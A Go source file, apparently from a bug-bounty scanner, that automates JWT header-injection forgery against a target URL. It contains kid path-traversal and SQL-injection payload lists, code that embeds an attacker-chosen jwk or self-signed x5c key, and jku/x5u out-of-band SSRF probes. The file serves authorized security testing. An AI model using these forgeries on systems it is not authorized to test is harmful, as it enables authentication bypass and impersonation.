package jwtscan

// JOSE header-parameter injection: kid / jwk / x5c / jku / x5u.
//
// RFC 7515 lets a JWT's own header tell the verifier WHICH key to use
// ("kid"), or even carry/point at the key itself ("jwk", "x5c", "jku",
// "x5u"). A verifier that trusts those attacker-controlled fields lets
// anyone mint a valid token without ever learning the real key:
//
//   - kid path traversal: kid is used as a filesystem path to read the
//     HMAC key. kid=../../../dev/null makes the key the empty byte
//     string, so an HS256 token signed with "" verifies.
//   - kid SQL injection: kid is concatenated into a "SELECT key FROM
//     keys WHERE kid='...'" lookup. kid=x' UNION SELECT 'K'-- makes the
//     key a value WE chose.
//   - embedded jwk (CVE-2018-0114 class): the verifier uses the public
//     key embedded in the token's own header -- we embed ours and sign
//     with the matching private key.
//   - embedded x5c: same idea via a self-signed certificate chain the
//     verifier never validates against a trust anchor.
//   - jku / x5u: the verifier fetches the key set / certificate from a
//     header-supplied URL. Without a host serving our JWKS we can't
//     finish the forgery, but an out-of-band callback proves the server
//     dereferences an attacker-chosen URL (SSRF + forgery precondition).
//
// FALSE-POSITIVE DESIGN (every rule below exists to stop one specific
// misattribution, not as decoration):
//
//  1. Acceptance is judged ONLY by this package's existing two-baseline,
//     reproduce-twice oracle (captureBaseline + replayAndReproduce +
//     looksAuthenticated): the forged token must answer EXACTLY like the
//     real token, differ from no-credentials, and reproduce on a second
//     independent request. Baselines that can't be told apart -> no test.
//  2. Global control FIRST: the original header+claims with a corrupted
//     signature. If THAT is accepted, the server simply doesn't verify
//     signatures, and any "kid/jwk accepted" result would be a misread of
//     that one root cause -- so it is reported as exactly that, and the
//     header-injection tests are skipped.
//  3. Per-attack control AFTER a hit: the identical injected header, but
//     signed with a key the injection does NOT yield (random HMAC secret
//     / a different RSA key than the one embedded). The verdict is kept
//     ONLY if that control is cleanly rejected -- proving the server
//     really derived its key from our injected kid/jwk/x5c, not that the
//     injected header merely routed verification onto some lax path.
//  4. jku/x5u is reported only on a real OOB interaction carrying the
//     per-attempt token (oob.Confirmer), never on timing, and never as
//     Exploited: a fetch proves dereferencing, not forgery.

import (
	"context"
	"crypto"
	"crypto/rand"
	"crypto/rsa"
	"crypto/sha256"
	"crypto/x509"
	"crypto/x509/pkix"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"math/big"
	"time"

	"bbtool/internal/oob"
)

// kidTraversalPayloads point kid at /dev/null, whose content (zero bytes)
// is identical on every Unix host -- the only universally-known file
// content, which is what makes this generic. HMAC pads its key with zero
// bytes to the block size, so the empty key verifies regardless of how
// the server reads the file.
var kidTraversalPayloads = []string{
	"../../../../../../../../../../dev/null",
	"/dev/null",
	"....//....//....//....//....//....//....//dev/null",
}

// kidSQLiTemplates are kid values that make a "SELECT <key> ... WHERE
// kid='<kid>'" lookup return %s (our chosen key). Covers single/double-
// quoted and numeric contexts, plus Oracle's mandatory FROM DUAL.
var kidSQLiTemplates = []string{
	"bbtool-nokid' UNION SELECT '%s'-- -",
	"bbtool-nokid' UNION SELECT '%s' FROM DUAL-- -",
	"bbtool-nokid\" UNION SELECT \"%s\"-- -",
	"0 UNION SELECT '%s'-- -",
}

func randHex(n int) string {
	b := make([]byte, n)
	_, _ = rand.Read(b)
	return hex.EncodeToString(b)
}

func cloneMap(m map[string]any) map[string]any {
	out := make(map[string]any, len(m))
	for k, v := range m {
		out[k] = v
	}
	return out
}

// signRS256 produces header.payload.sig with RSASSA-PKCS1-v1_5/SHA-256.
func signRS256(header, payload map[string]any, key *rsa.PrivateKey) (string, error) {
	hb, err := json.Marshal(header)
	if err != nil {
		return "", err
	}
	pb, err := json.Marshal(payload)
	if err != nil {
		return "", err
	}
	in := base64.RawURLEncoding.EncodeToString(hb) + "." + base64.RawURLEncoding.EncodeToString(pb)
	sum := sha256.Sum256([]byte(in))
	sig, err := rsa.SignPKCS1v15(rand.Reader, key, crypto.SHA256, sum[:])
	if err != nil {
		return "", err
	}
	return in + "." + base64.RawURLEncoding.EncodeToString(sig), nil
}

func publicJWK(pub *rsa.PublicKey, kid string) map[string]any {
	return map[string]any{
		"kty": "RSA",
		"e":   base64.RawURLEncoding.EncodeToString(big.NewInt(int64(pub.E)).Bytes()),
		"n":   base64.RawURLEncoding.EncodeToString(pub.N.Bytes()),
		"kid": kid,
		"use": "sig",
	}
}

func selfSignedCertDER(key *rsa.PrivateKey) ([]byte, error) {
	tmpl := &x509.Certificate{
		SerialNumber: big.NewInt(time.Now().UnixNano()),
		Subject:      pkix.Name{CommonName: "bbtool-jwt-x5c"},
		NotBefore:    time.Now().Add(-time.Hour),
		NotAfter:     time.Now().Add(24 * time.Hour),
		KeyUsage:     x509.KeyUsageDigitalSignature,
	}
	return x509.CreateCertificate(rand.Reader, tmpl, tmpl, &key.PublicKey, key)
}

// corruptSignature returns raw with its signature segment replaced by
// random bytes of the same length (or 32 bytes if it had none).
func corruptSignature(raw string) (string, bool) {
	header, payload, sig, _, ok := Decode(raw)
	if !ok {
		return "", false
	}
	n := len(sig)
	if n == 0 {
		n = 32
	}
	bad := make([]byte, n)
	_, _ = rand.Read(bad)
	if n == len(sig) && string(bad) == string(sig) {
		bad[0] ^= 0xff
	}
	forged, err := forge(header, payload, bad)
	return forged, err == nil
}

// headerAttack is one injected header plus the signing routine that the
// injection should make valid, and a control signer the injection must
// NOT make valid.
type headerAttack struct {
	name        string // human label, e.g. "kid path traversal"
	value       string // the injected value, for evidence
	sign        func() (string, error)
	signControl func() (string, error)
}

// accepted runs one forged token through the package oracle; true only on
// a reproduced, unambiguous match with the real-token baseline.
func accepted(ctx context.Context, targetURL string, carrier Carrier, forged string, bl baseline) (yes bool, raw string) {
	y, undecidable, _, _, r, err := replayAndReproduce(ctx, targetURL, carrier, forged, bl, looksAuthenticated)
	if err != nil || undecidable {
		return false, r
	}
	return y, r
}

// cleanlyRejected is the control's verdict: the server must answer it
// like an unauthenticated request (a decided "no", not an error/undecidable).
func cleanlyRejected(ctx context.Context, targetURL string, carrier Carrier, forged string, bl baseline) bool {
	y, undecidable, _, _, _, err := replayAndReproduce(ctx, targetURL, carrier, forged, bl, looksAuthenticated)
	return err == nil && !undecidable && !y
}

// TestHeaderInjection runs the kid / jwk / x5c forgeries (and, when an
// OOB confirmer is configured, jku / x5u dereference checks) for token t
// against targetURL. Returns only confirmed findings plus at most one
// informational "tested, none accepted" note; see the file comment for
// the false-positive rules every verdict passes through.
func TestHeaderInjection(ctx context.Context, t Token, targetURL string, confirmer oob.Confirmer, onAttempt func(string)) []Finding {
	if targetURL == "" {
		return nil
	}
	header, payload, _, _, ok := Decode(t.Raw)
	if !ok {
		return nil
	}
	say := func(s string) {
		if onAttempt != nil {
			onAttempt(s)
		}
	}
	carrier := CarrierFor(t)
	bl, err := captureBaseline(ctx, targetURL, carrier, t.Raw)
	if err != nil {
		return nil
	}
	if bl.realAuthStatus == bl.noAuthStatus && closeEnough(bl.realAuthLen, bl.noAuthLen) {
		return nil // endpoint doesn't distinguish auth -> no replay verdict is meaningful
	}

	// Rule 2: global signature-verification control.
	say("jwtscan: control -- replaying token from " + t.Source + " with a corrupted signature")
	if bad, ok := corruptSignature(t.Raw); ok {
		if yes, raw := accepted(ctx, targetURL, carrier, bad, bl); yes {
			return []Finding{{
				Title: "JWT signature not verified (corrupted signature accepted)", Severity: SeverityHigh, Exploited: true,
				Description: "A token from " + t.Source + " was replayed against " + targetURL + " with its signature replaced by random bytes " +
					"(header and claims untouched). The server answered exactly as it does for the real token -- and differently from a " +
					"request with no credentials -- on two independent requests. The signature is never checked, so anyone can edit " +
					"the claims (user id, role) and the server will trust them.",
				Evidence: bad, URL: targetURL, RawRequest: raw,
			}}
		} else if !cleanlyRejected(ctx, targetURL, carrier, bad, bl) {
			return nil // control itself undecidable -> nothing below could be attributed safely
		}
	}

	var attacks []headerAttack

	// kid path traversal -> empty HMAC key.
	for _, kid := range kidTraversalPayloads {
		h := cloneMap(header)
		h["alg"] = "HS256"
		h["kid"] = kid
		attacks = append(attacks, headerAttack{
			name: "kid path traversal", value: kid,
			sign:        func() (string, error) { return Resign(h, payload, "") },
			signControl: func() (string, error) { return Resign(h, payload, "bbtool-ctl-"+randHex(16)) },
		})
	}

	// kid SQL injection -> key we choose.
	for _, tpl := range kidSQLiTemplates {
		key := "bbtoolk" + randHex(8)
		kid := fmt.Sprintf(tpl, key)
		h := cloneMap(header)
		h["alg"] = "HS256"
		h["kid"] = kid
		attacks = append(attacks, headerAttack{
			name: "kid SQL injection", value: kid,
			sign:        func() (string, error) { return Resign(h, payload, key) },
			signControl: func() (string, error) { return Resign(h, payload, "bbtool-ctl-"+randHex(16)) },
		})
	}

	// Embedded jwk / x5c -> our own RSA key.
	ourKey, err1 := rsa.GenerateKey(rand.Reader, 2048)
	otherKey, err2 := rsa.GenerateKey(rand.Reader, 2048)
	if err1 == nil && err2 == nil {
		kid := "bbtool-" + randHex(6)
		hj := cloneMap(header)
		delete(hj, "x5c")
		delete(hj, "jku")
		delete(hj, "x5u")
		hj["alg"] = "RS256"
		hj["kid"] = kid
		hj["jwk"] = publicJWK(&ourKey.PublicKey, kid)
		jwkJSON, _ := json.Marshal(hj["jwk"])
		attacks = append(attacks, headerAttack{
			name: "embedded jwk", value: string(jwkJSON),
			sign:        func() (string, error) { return signRS256(hj, payload, ourKey) },
			signControl: func() (string, error) { return signRS256(hj, payload, otherKey) },
		})
		if der, err := selfSignedCertDER(ourKey); err == nil {
			hx := cloneMap(header)
			delete(hx, "jwk")
			delete(hx, "jku")
			delete(hx, "x5u")
			hx["alg"] = "RS256"
			hx["kid"] = kid
			hx["x5c"] = []string{base64.StdEncoding.EncodeToString(der)}
			attacks = append(attacks, headerAttack{
				name: "embedded x5c (self-signed certificate)", value: "self-signed CN=bbtool-jwt-x5c",
				sign:        func() (string, error) { return signRS256(hx, payload, ourKey) },
				signControl: func() (string, error) { return signRS256(hx, payload, otherKey) },
			})
		}
	}

	var out []Finding
	confirmedKinds := map[string]bool{}
	tried := 0
	for _, a := range attacks {
		if ctx.Err() != nil {
			break
		}
		if confirmedKinds[a.name] {
			continue // one confirmed variant per technique is enough
		}
		forged, err := a.sign()
		if err != nil {
			continue
		}
		tried++
		say("jwtscan: trying " + a.name + " (" + a.value + ") against " + targetURL)
		yes, raw := accepted(ctx, targetURL, carrier, forged, bl)
		if !yes {
			continue
		}
		// Rule 3: same injected header, wrong key -> must be rejected.
		ctl, err := a.signControl()
		if err != nil || !cleanlyRejected(ctx, targetURL, carrier, ctl, bl) {
			say("jwtscan: " + a.name + " looked accepted but its wrong-key control was not cleanly rejected -- not reported")
			continue
		}
		confirmedKinds[a.name] = true
		out = append(out, Finding{
			Title:     "JWT " + a.name + " forgery accepted",
			Severity:  SeverityHigh,
			Exploited: true,
			Description: fmt.Sprintf("A token from %s was forged by injecting the JOSE header value %q (%s) and signing with the key "+
				"that injection makes the server use. %s answered exactly as for the real token, and differently from no credentials, "+
				"on two independent requests. The identical forged header signed with a WRONG key was rejected, so the server really "+
				"derived its verification key from the attacker-controlled header. Anyone can mint valid tokens with arbitrary claims.",
				t.Source, a.value, a.name, targetURL),
			Evidence: forged, URL: targetURL, RawRequest: raw,
		})
	}

	// jku / x5u dereference, OOB-confirmed only.
	if confirmer != nil && err1 == nil {
		for _, field := range []string{"jku", "x5u"} {
			if ctx.Err() != nil {
				break
			}
			var forged, raw string
			say("jwtscan: trying " + field + " header pointing at an OOB callback host")
			confirmed, detail, err := confirmer.Confirm(ctx, func(host string) error {
				h := cloneMap(header)
				delete(h, "jwk")
				delete(h, "x5c")
				h["alg"] = "RS256"
				h["kid"] = "bbtool-" + randHex(6)
				if field == "jku" {
					h["jku"] = "https://" + host + "/.well-known/jwks.json"
				} else {
					h["x5u"] = "https://" + host + "/cert.pem"
				}
				f, err := signRS256(h, payload, ourKey)
				if err != nil {
					return err
				}
				forged = f
				_, _, _, r, err := replayRequest(ctx, targetURL, carrier, f)
				raw = r
				return err
			})
			if err != nil || !confirmed {
				continue
			}
			out = append(out, Finding{
				Title:    "JWT " + field + " header URL fetched by server (out-of-band confirmed)",
				Severity: SeverityMedium,
				Description: "A token from " + t.Source + " was replayed against " + targetURL + " with its \"" + field + "\" header pointing at a " +
					"unique out-of-band callback host, and a real interaction for that exact host arrived: the server dereferences a " +
					"key URL taken from the attacker-controlled token header. That is a server-side request primitive, and if the " +
					"fetched key is then trusted, a full token-forgery vector (host a JWKS/certificate there and sign with its key). " +
					"Forgery itself was NOT proven here. Interaction: " + detail,
				Evidence: forged, URL: targetURL, RawRequest: raw,
			})
		}
	}

	if len(out) == 0 && tried > 0 {
		out = append(out, Finding{
			Title: "JWT kid/jwk/x5c header-injection forgeries rejected", Severity: SeverityInfo,
			Description: fmt.Sprintf("Tried %d kid path-traversal / kid SQL-injection / embedded jwk / embedded x5c forgeries of a token from %s against %s; none was accepted.",
				tried, t.Source, targetURL),
			URL: targetURL,
		})
	}
	return out
}
